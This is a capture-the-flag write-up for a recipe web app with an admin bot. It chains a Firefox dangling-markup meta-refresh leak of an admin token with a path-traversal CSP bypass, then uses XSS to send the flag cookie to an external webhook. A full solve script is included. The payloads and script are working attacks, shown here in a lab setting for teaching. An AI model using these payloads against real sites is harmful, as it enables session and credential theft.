## Anyone can cook!  

<img src="images/chall.png" width=600>

This challenge involves a recipe webapp running on port `3000` and an admin bot running on port `4000`. From this setup alone, we can infer that this is a XSS chall.  

```yaml
services:
  app:
    build: ./deploy/app
    container_name: app
    environment:
    - ADMIN_USERNAME=admin
    - ADMIN_PASSWORD=fake_admin_password
    - JWT_SECRET=fake_jwt_secret
    ports:
      - "3000:3000"

  bot:
    build: ./deploy/bot
    container_name: bot
    environment:
      - TARGET_ORIGIN=http://app:3000
      - PUPPETEER_PRODUCT=firefox
      - PUPPETEER_SKIP_CHROMIUM_DOWNLOAD=true
      - ADMIN_USERNAME=admin
      - ADMIN_PASSWORD=fake_admin_password
    ports:
      - "4000:4000"
    depends_on:
      - app
```

The admin bot isn't particularly interesting, as it just visits a supplied endpoint on the recipe webapp with an admin account and the flag cookie.  

However, one thing to note is that the bot's `puppeteer` specifically uses Firefox as its admin browser.  

```js
app.post('/report', async (req, res) => {
  const path = (req.body.path || '').toString();
  if (!path.startsWith('/')) return res.status(400).send('path must start with /');

  const url = TARGET_ORIGIN + path;
  console.log(url);
  try {
    const browser = await puppeteer.launch({
      headless: true,
      product: 'firefox',
      executablePath: "/usr/bin/firefox",
      ignoreHTTPSErrors: true
    });
    const page = await browser.newPage();
    await page.goto(`${TARGET_ORIGIN}/login`, { waitUntil: 'domcontentloaded' });
    await page.type('input[name="username"]', ADMIN_USERNAME, { delay: 10 });
    await page.type('input[name="password"]', ADMIN_PASSWORD, { delay: 10 });
    await Promise.all([
      page.click('button[type="submit"]'),
      page.waitForNavigation({ waitUntil: "domcontentloaded" })
    ]);

    const cookie = {
      name: 'FLAG',
      value: FLAG,
      domain: 'app',
      path: '/',
      httpOnly: false
    };
    await page.setCookie(cookie);

    await page.goto(url, { timeout: 3000 });
    await sleep(2000);

    await page.close();
    await browser.close();
    res.json({ ok: true, visited: url });
  } catch (e) {
    console.error(e);
    res.status(500).json({ ok: false, error: e.message });
  }
});
```

We can also see that the bot container makes a lot of effort to set Firefox as its `puppeteer` browser. This info will come in handy later on.  

```dockerfile
FROM node:22-slim

WORKDIR /app
ENV PORT=4000

RUN apt-get update && apt-get install -y \
    ca-certificates \
    firefox-esr \
    libnss3 libx11-xcb1 libxcomposite1 libxdamage1 libxfixes3 \
    libxrandr2 libatk1.0-0 libgtk-3-0 libgbm1 libasound2 && \
    rm -rf /var/lib/apt/lists/*

COPY . .
RUN mv flag / && \
    chmod 444 /flag

RUN npm install --omit=dev

EXPOSE $PORT
CMD ["node", "server.js"]
```

Looking at the recipe webapp, we can see that normal recipe uploads are heavily sanitised with `DOMPurify`.  

```js
router.post('/recipe/upload', requireAuth, (req, res) => {
  let { name, ingredients, steps } = req.body;

  name = (name ?? '').toString();
  ingredients = (ingredients ?? '').toString();
  steps = (steps ?? '').toString();

  const cleanName = DOMPurify.sanitize(name, { ALLOWED_TAGS: [], ALLOWED_ATTR: [] }).trim();
  const cleanIngredients = DOMPurify.sanitize(ingredients, { ALLOWED_TAGS: [], ALLOWED_ATTR: [] }).trim();
  const cleanSteps = DOMPurify.sanitize(steps, { ALLOWED_TAGS: [], ALLOWED_ATTR: [] }).trim();

  if (cleanName.length === 0) return res.status(400).send('name is required');
  if (cleanName.length > 100) return res.status(400).send('name too long');
  if (cleanIngredients.length > 200 || cleanSteps.length > 1000) {
    return res.status(400).send('content too long');
  }

  const date = new Date().toISOString();
  const filename = `${Date.now()}-${nanoid(6)}.json`;
  const filePath = path.join(uploadsDir, filename);

  const data = {
    username: req.session.user.username,
    name: cleanName,
    ingredients: ingredients,
    step: cleanSteps,
    date    
  };

  fs.writeFileSync(filePath, JSON.stringify(data, null, 2));
  
  db.run(
    'INSERT INTO recipes(user_id, name, ingredients, steps, date, filename) VALUES(?,?,?,?,?,?)',
    [req.session.user.id, cleanName, ingredients, cleanSteps, date, filename],
    function (err) {
      if (err) return res.status(500).send('DB error');
      
      res.redirect(`/recipe?id=${this.lastID}`);
    }
  );
});
```

Interestingly, recipe updates do not perform any sanitisation on user-supplied values. However, an admin token is required to use this endpoint.  

From this, we can deduce that we are meant to retrieve the admin token somehow to allow us to bypass the sanitisation and inject a XSS payload into the recipe.  

```js
router.post('/api/recipe/update', (req, res) => {
  const id = parseInt(req.body.id, 10);
  const token = req.body.token || '';
  let { name, ingredients, steps } = req.body;

  const user = req.session.user;
  if (!user) return res.status(401).json({ error: 'Login required' });

  const decoded = verifyJWT(token);
  if (!decoded || !decoded.is_admin) {
    return res.status(403).json({ error: 'Admin token required' });
  }

  db.get(`SELECT * FROM recipes WHERE id = ?`, [id], (err, recipe) => {
    if (err || !recipe) return res.status(404).json({ error: 'Recipe not found' });

    db.run(
      `UPDATE recipes SET name = ?, ingredients = ?, steps = ? WHERE id = ?`,
      [name, ingredients, steps, id],
      function (uerr) {
        if (uerr) return res.status(500).json({ error: 'DB error' });

        try {
          const filePath = path.join(uploadsDir, recipe.filename);
          const jsonData = {
            username: user.username,
            name: name,
            ingredients,
            steps,
            date: recipe.date
          };

          fs.writeFileSync(filePath, JSON.stringify(jsonData, null, 2), 'utf-8');
        } catch (writeErr) {
          return res.status(200).json({ ok: true, updatedId: id, fileWarning: 'File write failed' });
        }

        res.json({ ok: true, updatedId: id });
      }
    );
  });
});
```

Another important detail is that the app enforces a CSP on the `/recipe` endpoint that renders recipe details, but not on the `/user` endpoint.  

```js
// middleware.js
export function csp(req, res, next) {
  const nonce = crypto.randomBytes(16).toString('base64');
  res.locals.cspNonce = nonce;

  res.setHeader(
    "Content-Security-Policy",
    `default-src 'self'; script-src 'self' 'nonce-${nonce}'; object-src 'none'; base-uri 'self';`
  );
  next();
}

// routes.js
router.get('/recipes', csp, (_req, res) => {
  res.render('recipes', {title: 'Recipes'});
});

router.get('/recipe', csp, (_req, res) => {
  res.render('recipe_detail', {title: 'Recipe'});
});

router.get('/user', async (req, res) => {
  const id = parseInt(req.query.id, 10);
  const user = await getUserById(id);
  if (!user) return res.status(404).send('User not found');

  res.render('index', {
    profile: { username: user.username, userId: user.id },
    title: 'My Page'
  });
});
```

Looking at the `index.ejs` template for `/user` we can immediately spot two sinks in the client-side script.  

The script calls `fetch('/api/recipes/user/' + id)` without any sanitisation of the `id` URL parameter, and later puts the recipe name into an `.innerHTML`. This leads to a path normalisation and XSS vector, where if we set `id` to `/user?id=1/../../../recipe/<recipe id>`, the script will fetch our recipe containing the XSS payload and inject it into the HTML layout, allowing us to bypass the CSP enforced on `/recipe`.  

```html
<p>This is a simple recipe management system. Please use the top menu.</p>

<% if (typeof profile !== 'undefined') { %>
  <h2>@<%= profile.username %>'s Recipes</h2>
  <ul id="recipe-list"></ul>

  <script>
  window.onload = async () => {
    const userId = <%- JSON.stringify(profile.userId) %>;
    const ul = document.getElementById('recipe-list');
    try {
      const params = new URLSearchParams(location.search);
      const id = params.get('id');
      const resp = await fetch('/api/recipes/user/' + id);
      let rows = await resp.json();
      if (!Array.isArray(rows)) {
        rows = [rows];
      }
      if (rows.length === 0) {
        ul.textContent = 'No recipes found.';
        return;
      }
      ul.innerHTML = '';
      for (const row of rows) {
        const li = document.createElement('li');

        const a = document.createElement('a');
        a.href = `/recipe?id=${encodeURIComponent(row.id)}`;
        a.innerHTML = row.name;

        const span = document.createElement('span');
        span.innerHTML = ` - ${row.date}`;

        li.appendChild(a);
        li.appendChild(span);
        ul.appendChild(li);
      }
    } catch (e) {
      ul.textContent = 'Network Error';
      console.error(e);
    }
  };
  </script>
<% } %>
```

Now that we know the general exploit path, we first need to figure out how to retrieve the admin token.  

In the `recipe_detail.ejs` template for `/recipe`, we will notice that the client-side script renders the recipe by dynamically injecting the recipe details into a HTML string to be added to the page. There isn't any proper escaping or sanitisation, thus giving us a HTML injection vulnerability.  

Also, if an admin vists the page, the script will insert a delete button in between the recipe ingredients and steps, containing the admin token. However, since we are still restricted by the CSP at this stage, we don't have arbitrary JS execution to exfil the token.  

```html
<div id="view"></div>
<script nonce="<%= cspNonce %>">
const me = <%- JSON.stringify(currentUser || null) %>;
let deleteButtonForm = "";
(async function(){
  const params = new URLSearchParams(location.search);
  const id = params.get('id');
  if (!id) {
    document.getElementById('view').textContent = 'No id';
    return;
  }
  const r = await (await fetch('/api/recipe/' + id)).json();
  if (r.error) return document.getElementById('view').textContent = r.error;
  
  if (me && (me.id === r.user_id || me.is_admin)){
    deleteButtonForm = `<form method="get" action="/api/recipe/delete">
      <input type="hidden" name="id" value="${r.id}">
      <input type="hidden" name="token" value="${me.token}">
      <button type="submit">Delete</button>
    </form>`;
  }

  const container = document.getElementById('view');
  container.innerHTML = `
    <h2>${r.name}</h2>
    <p>Author: <a href="/user?id=${r.author_id}">@${r.author}</a> | Date: ${r.date}</p>
    <h3>Ingredients</h3>
    <pre>${r.ingredients}</pre>
    ${deleteButtonForm}
    <h3>Instructions</h3>
    <pre>${r.steps}</pre>`;
})();
</script>
```

Luckily, if we recall that the admin bot uses Firefox as its browser, we will realise that Firefox has a dangling markup parsing quirk.  

If we inject a `<meta>` element with an unclosed `content` string, we can abuse the dangling markup quirk to force the browser to parse subsequent lines as part of the redirect URL, which will result in the entire form containing the admin token to be consumed as well.  

After that, we just have to close `<meta>` tag in `r.steps` with `'>` and the `<meta>` redirect will fire, allowing us to exfiltrate the admin token without violating the CSP.  

```html
</pre><meta http-equiv=refresh content='0;url=<webhook>/?e=
```

Conceptually, the HTML layout will look something like this once our payload has been inserted by the client-side script.    

```html
<pre></pre><meta http-equiv=refresh content='0;url=<webhook>/?e=</pre>
<form method="get" action="/api/recipe/delete">
    <input type="hidden" name="id" value="${r.id}">
    <input type="hidden" name="token" value="${me.token}">
    <button type="submit">Delete</button>
</form>
<h3>Instructions</h3>
<pre>'></pre>
```

Uploading a recipe with our HTML injection payload and reporting it to the admin bot will then exfiltrate the admin token to our webhook.  

```python
payload = "</pre><meta http-equiv=refresh content='0;url=%s/?e=<webhook>"

res = s.post(f"{url}/recipe/upload", data={
    "name": "a",
    "ingredients": payload,
    "steps": "'>"
}, allow_redirects=False)

recipe_id = re.findall(r'/recipe\?id=([0-9]+)', res.headers['Location'])[0]
print("> Recipe ID:", recipe_id)

res = s.post(f"{bot}/report", data={
    "path": f'/recipe?id={recipe_id}'
})
```

Now that we have the admin token, we can then proceed with the XSS exploit chain we mapped out earlier.  

We can first use the admin token to update our uploaded recipe with a XSS payload that exfils the flag cookie to our webhook.  

```python
payload = "<img src=x onerror=location.href=`<webhook/?e=${encodeURIComponent(document.cookie)}`>"

res = s.post(url + "/api/recipe/update", data={
    "id": recipe_id,
    "token": token,
    "name": payload,
    "ingredients": "a",
    "steps": "a"
})
```

After that, we just have to use the path normalisation discrepancy we identified earlier to completely bypass the CSP and get arbitrary JS execution for our XSS payload to work.  

```python
res = s.post(f"{bot}/report", data={
    "path": f"/user?id=1/../../../recipe/{recipe_id}"
})
```

Below is my full solve script for this challenge.  

```python
import requests
import re

url = "http://host3.dreamhack.games:10517/"
bot = "http://host3.dreamhack.games:9613/"
webhook = "https://hohycgk.request.dreamhack.games"

s = requests.Session()

creds = {
    'username': 'hacked',
    'password': 'hacked'
}

# login
res = s.post(f"{url}/register", data=creds)
res = s.post(url + "/login", data=creds)

assert res.status_code == 200
print("> Logged in")

# exfil admin jwt
payload = "</pre><meta http-equiv=refresh content='0;url=%s/?e=" % webhook

res = s.post(f"{url}/recipe/upload", data={
    "name": "a",
    "ingredients": payload,
    "steps": "'>"
}, allow_redirects=False)

recipe_id = re.findall(r'/recipe\?id=([0-9]+)', res.headers['Location'])[0]
print("> Recipe ID:", recipe_id)

res = s.post(f"{bot}/report", data={
    "path": f'/recipe?id={recipe_id}'
})

assert res.json()['ok']
print("> Reported stage 1 payload")

# xss to exfil flag
token = input("Enter token: ")

payload = "<img src=x onerror=location.href=`%s/?e=${encodeURIComponent(document.cookie)}`>" % webhook

res = s.post(url + "/api/recipe/update", data={
    "id": recipe_id,
    "token": token,
    "name": payload,
    "ingredients": "a",
    "steps": "a"
})

assert res.status_code == 200
print("> Updated payload recipe")

res = s.post(f"{bot}/report", data={
    "path": f"/user?id=1/../../../recipe/{recipe_id}"
})

assert res.json()['ok']
print("> Reported stage 2 payload")
```

Flag: `DH{Qu0te_from_ Ratatoui11e_2007:Xtr7yEDOQDtXfxSYFHjjoQ==}`